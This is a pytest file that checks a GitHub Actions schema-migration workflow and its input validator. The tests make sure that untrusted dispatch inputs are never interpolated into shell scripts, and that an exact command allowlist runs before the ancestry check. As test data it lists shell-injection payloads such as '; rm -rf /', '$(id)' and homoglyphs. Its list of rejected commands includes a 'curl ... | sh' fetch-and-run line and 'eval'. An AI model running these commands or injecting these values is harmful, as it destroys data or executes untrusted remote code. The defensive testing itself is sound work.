"""Gate M dispatch inputs must not be interpolated into run: scripts.

The workflow_dispatch strings are untrusted. These tests parse the Gate M
workflow and exercise the allowlist used before any AWS call. They do not
contact GitHub or AWS.
"""

from __future__ import annotations

import importlib.util
import re
import subprocess
import sys
from pathlib import Path

import pytest
import yaml


REPOSITORY_ROOT = Path(__file__).resolve().parents[2]
WORKFLOW_PATH = REPOSITORY_ROOT / "AWS" / "archive" / "workflows" / "retired-release" / "cd01-pr06b-schema-migration-pre-v040.yml"
VALIDATOR_PATH = REPOSITORY_ROOT / ".github" / "scripts" / "cd01" / "validate_gate_m_dispatch_inputs.py"

spec = importlib.util.spec_from_file_location("validate_gate_m_dispatch_inputs", VALIDATOR_PATH)
assert spec and spec.loader
validator = importlib.util.module_from_spec(spec)
spec.loader.exec_module(validator)

FREE_TEXT_ENV = {
    "migration_owner": "OWNER",
    "backup_restore_evidence_ref": "BACKUP_EVIDENCE",
    "maintenance_window_ref": "WINDOW_EVIDENCE",
}
FREE_TEXT_LABELS = {
    "migration_owner": "Migration owner has an invalid format.",
    "backup_restore_evidence_ref": "Backup/restore evidence reference has an invalid format.",
    "maintenance_window_ref": "Maintenance window reference has an invalid format.",
}
# Shell, quote, newline, homoglyph, and length attacks. None of these strings
# are substrings of the validator's generic error text.
INJECTION_PAYLOADS = [
    "$(id)",
    "`id`",
    "; rm -rf /",
    "ok\n; rm -rf /",
    "ok\r\n; rm -rf /",
    'ok"; rm -rf /',
    "ok'; rm -rf /",
    "${IFS}",
    "${IFS}rm",
    "Ada${IFS}Lovelace",
    "Аdmin",  # Cyrillic A
    "operаtor",  # Cyrillic a
    "operator\u200b",
    "ｏperator",  # fullwidth o
    "operator\u202e",
    "operator\x00name",
    "operator\tname",
    "",
    "A" * 10000,
    "O'Brien",
    'Ada "Lovelace"',
]
LEGIT_FREE_TEXT = {
    "migration_owner": ["Ada Lovelace", "ada.lovelace", "ops-lead_1", "A", "A" * 80],
    "backup_restore_evidence_ref": [
        "https://github.com/shnnzdx/Cadensy/actions/runs/45046230145",
        "CHG-2026-1130",
        "backup.rehearsal/2026-11-22",
        "A" * 200,
    ],
    "maintenance_window_ref": [
        "https://github.com/shnnzdx/Cadensy/issues/65",
        "WINDOW-2026-1130",
        "ops/maintenance/window-42",
        "B" * 200,
    ],
}
SOURCE_SHA = "b" * 40
MIGRATION_DIGEST = "sha256:" + "a" * 64
MIGRATION_IMAGE = (
    "448678332746.dkr.ecr.us-east-1.amazonaws.com/tripsync-backend@" + MIGRATION_DIGEST
)
TASK_ARN = (
    "arn:aws:ecs:us-east-1:448678332746:task/tripsync-cluster/"
    + "3995fcb60ca3417e87dd87fa891cf65a"
)
CONFIRMATION = "EXECUTE_PR06B_SCHEMA_MIGRATION"


def _workflow() -> dict:
    return yaml.load(WORKFLOW_PATH.read_text(encoding="utf-8"), Loader=yaml.BaseLoader)


def _run_steps(workflow: dict):
    for job_name, job in workflow["jobs"].items():
        for step in job.get("steps", []):
            if "run" in step:
                yield job_name, step


def _legit(**overrides) -> dict:
    values = {
        "source_sha": SOURCE_SHA,
        "migration_digest": MIGRATION_DIGEST,
        "migration_mode": "initial",
        "expected_start": validator.INITIAL_START,
        "migration_owner": "Ada Lovelace",
        "backup_restore_evidence_ref": "https://github.com/shnnzdx/Cadensy/actions/runs/45046230145",
        "maintenance_window_ref": "CHG-2026-1130",
        "confirmation": CONFIRMATION,
        "migration_task": TASK_ARN,
        "migration_status": validator.VERIFIED_STATUS,
        "migration_image": MIGRATION_IMAGE,
    }
    values.update(overrides)
    return values


def test_run_scripts_contain_no_untrusted_expressions():
    """No inputs, github.event, head ref, or any other ${{ }} inside run:."""

    workflow = _workflow()
    offenders: list[str] = []
    for job_name, step in _run_steps(workflow):
        script = step["run"]
        if "${{" in script:
            offenders.append(f"{job_name} / {step.get('name')}: {script}")
    assert offenders == []


def test_free_text_inputs_are_mapped_through_env_and_quoted():
    workflow = _workflow()
    for input_name, env_name in FREE_TEXT_ENV.items():
        expression = "${{ inputs." + input_name + " }}"
        mapped: list[str] = []
        for _job_name, step in _run_steps(workflow):
            env = step.get("env") or {}
            if expression not in env.values():
                continue
            assert env[env_name] == expression
            assert expression not in step["run"]
            assert '"${' + env_name + '}"' in step["run"]
            mapped.append(step["name"])
        assert mapped == [
            "Fail closed unless Main has required reviewers and evidence references are present",
            "Validate immutable Gate M inputs",
            "Write Gate M evidence summary",
        ]


# Commands permitted before main ancestry in a job that checked out source_sha.
# Membership is exact: a new command, even a comment, fails until it is added here.
PRE_ANCESTRY_ALLOWLIST = frozenset(
    {
        "set -euo pipefail",
        "# Plain git in this shell only. source_sha scripts run after ancestry passes.",
        '[[ "${SOURCE_SHA}" =~ ^[0-9a-f]{40}$ ]]',
        '[[ "${MIGRATION_DIGEST}" =~ ^sha256:[0-9a-f]{64}$ ]]',
        'resolved_sha="$(git rev-parse --verify "${SOURCE_SHA}^{commit}")"',
        'test "${resolved_sha}" = "${SOURCE_SHA}"',
        'actual_sha="$(git rev-parse HEAD)"',
        'test "${actual_sha}" = "${SOURCE_SHA}"',
        "git fetch --no-tags origin +refs/heads/main:refs/remotes/origin/main",
    }
)
QUALIFIED_MAIN = "refs/remotes/origin/main"
ANCESTRY_FETCH = "git fetch --no-tags origin +refs/heads/main:refs/remotes/origin/main"
ANCESTRY_CHECK = 'git merge-base --is-ancestor "${resolved_sha}" refs/remotes/origin/main'
# Short ref, not the fully-qualified remote-tracking ref that contains the same text.
SHORT_ORIGIN_MAIN = re.compile(r"(?<![\w/])origin/main(?!\w)")


def _significant_lines(script: str) -> list[str]:
    return [line.strip() for line in script.splitlines() if line.strip()]


def _checks_out_source_sha(job: dict) -> bool:
    for step in job.get("steps", []):
        if not str(step.get("uses", "")).startswith("actions/checkout@"):
            continue
        if "inputs.source_sha" in str((step.get("with") or {}).get("ref", "")):
            return True
    return False


def _ancestry_step_index(steps: list) -> int:
    return next(
        index
        for index, step in enumerate(steps)
        if "git merge-base --is-ancestor" in step.get("run", "")
    )


def test_pre_ancestry_run_lines_match_exact_allowlist():
    """Every command before ancestry is an exact allowlisted line.

    This covers the migrate job and any other job that checks out source_sha.
    A line that merely starts with python, bash, sh, or source is not enough:
    unlisted git, eval, curl, and comment lines fail too.
    """

    workflow = _workflow()
    for job in workflow["jobs"].values():
        for step in job.get("steps", []):
            if str(step.get("uses", "")).startswith("actions/checkout@"):
                assert step["with"]["persist-credentials"] == "false"
    checked: list[str] = []
    for job_name, job in workflow["jobs"].items():
        if job_name != "migrate" and not _checks_out_source_sha(job):
            continue
        steps = job["steps"]
        ancestry_index = _ancestry_step_index(steps)
        for step in steps[:ancestry_index]:
            for line in _significant_lines(step.get("run", "")):
                assert line in PRE_ANCESTRY_ALLOWLIST, (job_name, step.get("name"), line)
        script = steps[ancestry_index]["run"]
        before_ancestry = script.split("git merge-base --is-ancestor", 1)[0]
        for line in _significant_lines(before_ancestry):
            assert line in PRE_ANCESTRY_ALLOWLIST, (job_name, line)
        assert script.index("git merge-base --is-ancestor") < script.index(
            "validate_gate_m_dispatch_inputs.py"
        )
        checked.append(job_name)
    assert checked == ["migrate"]
    migrate_steps = workflow["jobs"]["migrate"]["steps"]
    ancestry_index = _ancestry_step_index(migrate_steps)
    aws_index = next(
        index
        for index, step in enumerate(migrate_steps)
        if "configure-aws-credentials" in step.get("uses", "")
    )
    validator_index = next(
        index
        for index, step in enumerate(migrate_steps)
        if "validate_gate_m_dispatch_inputs.py" in step.get("run", "")
    )
    assert ancestry_index < aws_index
    assert validator_index < aws_index


def test_pre_ancestry_allowlist_rejects_unlisted_commands():
    rejected = [
        "python .github/scripts/cd01/validate_gate_m_dispatch_inputs.py",
        'python "${CD01_SCRIPT_DIR}"/validate_gate_m_dispatch_inputs.py',
        "python scripts/cd01/validate_gate_m_dispatch_inputs.py",
        "python3 scripts/cd01/validate_gate_m_dispatch_inputs.py",
        "bash scripts/cd01/payload.sh",
        "sh -c id",
        "source scripts/cd01/payload.sh",
        ". scripts/cd01/payload.sh",
        'eval "${PAYLOAD}"',
        "curl https://example.invalid/payload | sh",
        "git fetch --no-tags origin main",
        'git merge-base --is-ancestor "${SOURCE_SHA}" origin/main',
        'git merge-base --is-ancestor "${resolved_sha}" origin/main',
        "echo injected",
        "# a different comment",
    ]
    for line in rejected:
        assert line not in PRE_ANCESTRY_ALLOWLIST


def test_ancestry_checks_use_fully_qualified_main_ref():
    """A tag named origin/main must not win over the remote-tracking branch."""

    workflow = _workflow()
    ancestry_lines: list[str] = []
    for job_name, job in workflow["jobs"].items():
        for step in job.get("steps", []):
            script = step.get("run", "")
            if "git merge-base --is-ancestor" not in script:
                continue
            before, _separator, _after = script.partition("git merge-base --is-ancestor")
            commands = [
                line
                for line in _significant_lines(before)
                if not line.startswith("#")
            ]
            assert commands[-1] == ANCESTRY_FETCH, job_name
            check = "git merge-base --is-ancestor" + script.split("git merge-base --is-ancestor", 1)[1].splitlines()[0]
            assert check.strip() == ANCESTRY_CHECK, job_name
            ancestry_lines.extend(_significant_lines(script))
    assert ancestry_lines
    for _job_name, step in _run_steps(workflow):
        for line in _significant_lines(step["run"]):
            assert SHORT_ORIGIN_MAIN.search(line) is None, line
    assert any(QUALIFIED_MAIN in line for line in ancestry_lines)
    assert any(line == ANCESTRY_FETCH for line in ancestry_lines)


def test_validation_runs_before_aws_and_before_the_environment_api():
    workflow = _workflow()
    approval_steps = workflow["jobs"]["assert-migration-approval"]["steps"]
    approval = approval_steps[1]
    assert approval["run"].index("validate_gate_m_dispatch_inputs.py") < approval["run"].index("curl ")
    migrate_steps = workflow["jobs"]["migrate"]["steps"]
    validate = next(step for step in migrate_steps if step.get("id") == "inputs")
    aws = next(
        step for step in migrate_steps if "configure-aws-credentials" in step.get("uses", "")
    )
    assert migrate_steps.index(validate) < migrate_steps.index(aws)
    assert "validate_gate_m_dispatch_inputs.py" in validate["run"]
    migrate = next(step for step in migrate_steps if step.get("id") == "migrate")
    assert '--expected-start "$EXPECTED_START"' in migrate["run"]
    assert "steps.inputs.outputs.expected_start" not in migrate["run"]
    assert 'name: "EXPECTED_START", value: $expected_start' in migrate["run"]
    for _job_name, step in _run_steps(workflow):
        assert "eval " not in step["run"]


@pytest.mark.parametrize("field", list(FREE_TEXT_ENV))
@pytest.mark.parametrize("payload", INJECTION_PAYLOADS)
def test_free_text_injection_payloads_are_rejected(field, payload):
    with pytest.raises(validator.ContractError, match="invalid format") as raised:
        validator.validate_gate_m_dispatch_inputs(**{field: payload})
    assert str(raised.value) == FREE_TEXT_LABELS[field]
    if payload:
        assert payload not in str(raised.value)


@pytest.mark.parametrize("field", list(FREE_TEXT_ENV))
@pytest.mark.parametrize(
    "payload",
    [payload for payload in INJECTION_PAYLOADS if "\x00" not in payload],
)
def test_cli_rejects_injection_without_echoing_the_payload(field, payload):
    flag = "--" + field.replace("_", "-")
    completed = subprocess.run(
        [sys.executable, str(VALIDATOR_PATH), flag, payload],
        text=True,
        capture_output=True,
        check=False,
    )
    assert completed.returncode != 0
    assert completed.stdout == ""
    assert "invalid format" in completed.stderr
    if payload:
        assert payload not in completed.stderr
        assert payload not in completed.stdout


@pytest.mark.parametrize(
    ("field", "value"),
    [
        (field, value)
        for field, values in LEGIT_FREE_TEXT.items()
        for value in values
    ],
)
def test_legitimate_free_text_is_accepted(field, value):
    validator.validate_gate_m_dispatch_inputs(**{field: value})
    validator.validate_gate_m_dispatch_inputs(**_legit(**{field: value}))


def test_boundary_lengths_and_structured_identifiers():
    validator.validate_gate_m_dispatch_inputs(**_legit())
    with pytest.raises(validator.ContractError, match="Migration owner"):
        validator.validate_gate_m_dispatch_inputs(migration_owner="A" * 81)
    with pytest.raises(validator.ContractError, match="Backup/restore evidence reference"):
        validator.validate_gate_m_dispatch_inputs(backup_restore_evidence_ref="A" * 201)
    with pytest.raises(validator.ContractError, match="Maintenance window reference"):
        validator.validate_gate_m_dispatch_inputs(maintenance_window_ref=" https://example.com/window")
    with pytest.raises(validator.ContractError, match="Source SHA"):
        validator.validate_gate_m_dispatch_inputs(source_sha=SOURCE_SHA.upper())
    with pytest.raises(validator.ContractError, match="Source SHA"):
        validator.validate_gate_m_dispatch_inputs(source_sha=SOURCE_SHA + "$(id)")
    with pytest.raises(validator.ContractError, match="Migration runner digest"):
        validator.validate_gate_m_dispatch_inputs(migration_digest="sha256:" + "A" * 64)
    with pytest.raises(validator.ContractError, match="Migration runner digest"):
        validator.validate_gate_m_dispatch_inputs(migration_digest=MIGRATION_DIGEST + "\n")
    with pytest.raises(validator.ContractError, match="Migration image"):
        validator.validate_gate_m_dispatch_inputs(migration_image=MIGRATION_IMAGE + "; rm -rf /")
    with pytest.raises(validator.ContractError, match="Migration task ARN"):
        validator.validate_gate_m_dispatch_inputs(migration_task=TASK_ARN + "`id`")
    with pytest.raises(validator.ContractError, match="Migration status"):
        validator.validate_gate_m_dispatch_inputs(migration_status=validator.VERIFIED_STATUS + "$(id)")
    with pytest.raises(validator.ContractError, match="Confirmation"):
        validator.validate_gate_m_dispatch_inputs(confirmation=CONFIRMATION + "\n")
    validator.validate_gate_m_dispatch_inputs(
        source_sha=SOURCE_SHA,
        migration_digest=MIGRATION_DIGEST,
        migration_image=MIGRATION_IMAGE,
        migration_task=TASK_ARN,
        migration_status=validator.VERIFIED_STATUS,
        confirmation=CONFIRMATION,
    )


@pytest.mark.parametrize("start", sorted(validator.RECOVERY_STARTS))
def test_recovery_starts_are_accepted_and_initial_pairing_is_exact(start):
    validator.validate_gate_m_dispatch_inputs(migration_mode="recovery", expected_start=start)
    with pytest.raises(validator.ContractError, match="not approved"):
        validator.validate_gate_m_dispatch_inputs(migration_mode="initial", expected_start=start)


def test_initial_start_is_rejected_for_recovery_and_unknown_revisions_fail():
    validator.validate_gate_m_dispatch_inputs(
        migration_mode="initial",
        expected_start=validator.INITIAL_START,
    )
    with pytest.raises(validator.ContractError, match="not approved"):
        validator.validate_gate_m_dispatch_inputs(
            migration_mode="recovery",
            expected_start=validator.INITIAL_START,
        )
    with pytest.raises(validator.ContractError, match="invalid format"):
        validator.validate_gate_m_dispatch_inputs(
            migration_mode="initial",
            expected_start=validator.INITIAL_START + "; rm -rf /",
        )
    with pytest.raises(validator.ContractError, match="not approved"):
        validator.validate_gate_m_dispatch_inputs(
            migration_mode="recovery",
            expected_start="a" * 12,
        )
    with pytest.raises(validator.ContractError, match="invalid format"):
        validator.validate_gate_m_dispatch_inputs(migration_mode="initial; rm -rf /")


def test_cli_accepts_a_legitimate_dispatch_set():
    arguments = [
        sys.executable,
        str(VALIDATOR_PATH),
        "--source-sha",
        SOURCE_SHA,
        "--migration-digest",
        MIGRATION_DIGEST,
        "--migration-mode",
        "recovery",
        "--expected-start",
        "c8e1d4a90b27",
        "--migration-owner",
        "Ada Lovelace",
        "--backup-restore-evidence-ref",
        "https://github.com/shnnzdx/Cadensy/actions/runs/45046230145",
        "--maintenance-window-ref",
        "CHG-2026-1130",
        "--confirmation",
        CONFIRMATION,
        "--migration-task",
        TASK_ARN,
        "--migration-status",
        validator.VERIFIED_STATUS,
        "--migration-image",
        MIGRATION_IMAGE,
    ]
    completed = subprocess.run(arguments, text=True, capture_output=True, check=False)
    assert completed.returncode == 0, completed.stderr
    assert completed.stdout == ""


def test_cd01_tooling_location_is_resolved_after_ancestry():
    """Keep old immutable release commits usable without running unchecked scripts."""
    for filename in (
        "cd01-pr06b-schema-migration-pre-v040.yml",
        "release-pydantic-backend-pre-v040.yml",
        "release-pydantic-runtime-pre-v040.yml",
        "release-frontend-pre-v040.yml",
    ):
        path = REPOSITORY_ROOT / "AWS" / "archive" / "workflows" / "retired-release" / filename
        workflow = yaml.load(path.read_text(encoding="utf-8"), Loader=yaml.BaseLoader)
        scripts = [step.get("run", "") for job in workflow["jobs"].values() for step in job.get("steps", [])]
        resolver = next(script for script in scripts if "Ambiguous CD01 tooling directories" in script)
        assert resolver.index("git merge-base --is-ancestor") < resolver.index("Ambiguous CD01 tooling directories")
        assert "CD01_SCRIPT_DIR=.github/scripts/cd01" in resolver
        assert "CD01_SCRIPT_DIR=scripts/cd01" in resolver
        assert "CD01 tooling directory missing" in resolver
        assert 'echo "CD01_SCRIPT_DIR=${CD01_SCRIPT_DIR}" >> "${GITHUB_ENV}"' in resolver
        # A developer may retain ignored local compatibility tooling. GitHub
        # Actions checks out tracked files only, so assert the repository
        # contract instead of making this offline test depend on a workstation.
        tracked_legacy = subprocess.run(
            ["git", "ls-files", "--", "scripts/cd01"],
            cwd=REPOSITORY_ROOT,
            text=True,
            capture_output=True,
            check=True,
        )
        assert not tracked_legacy.stdout.strip()
        assert (REPOSITORY_ROOT / ".github" / "scripts" / "cd01").is_dir()
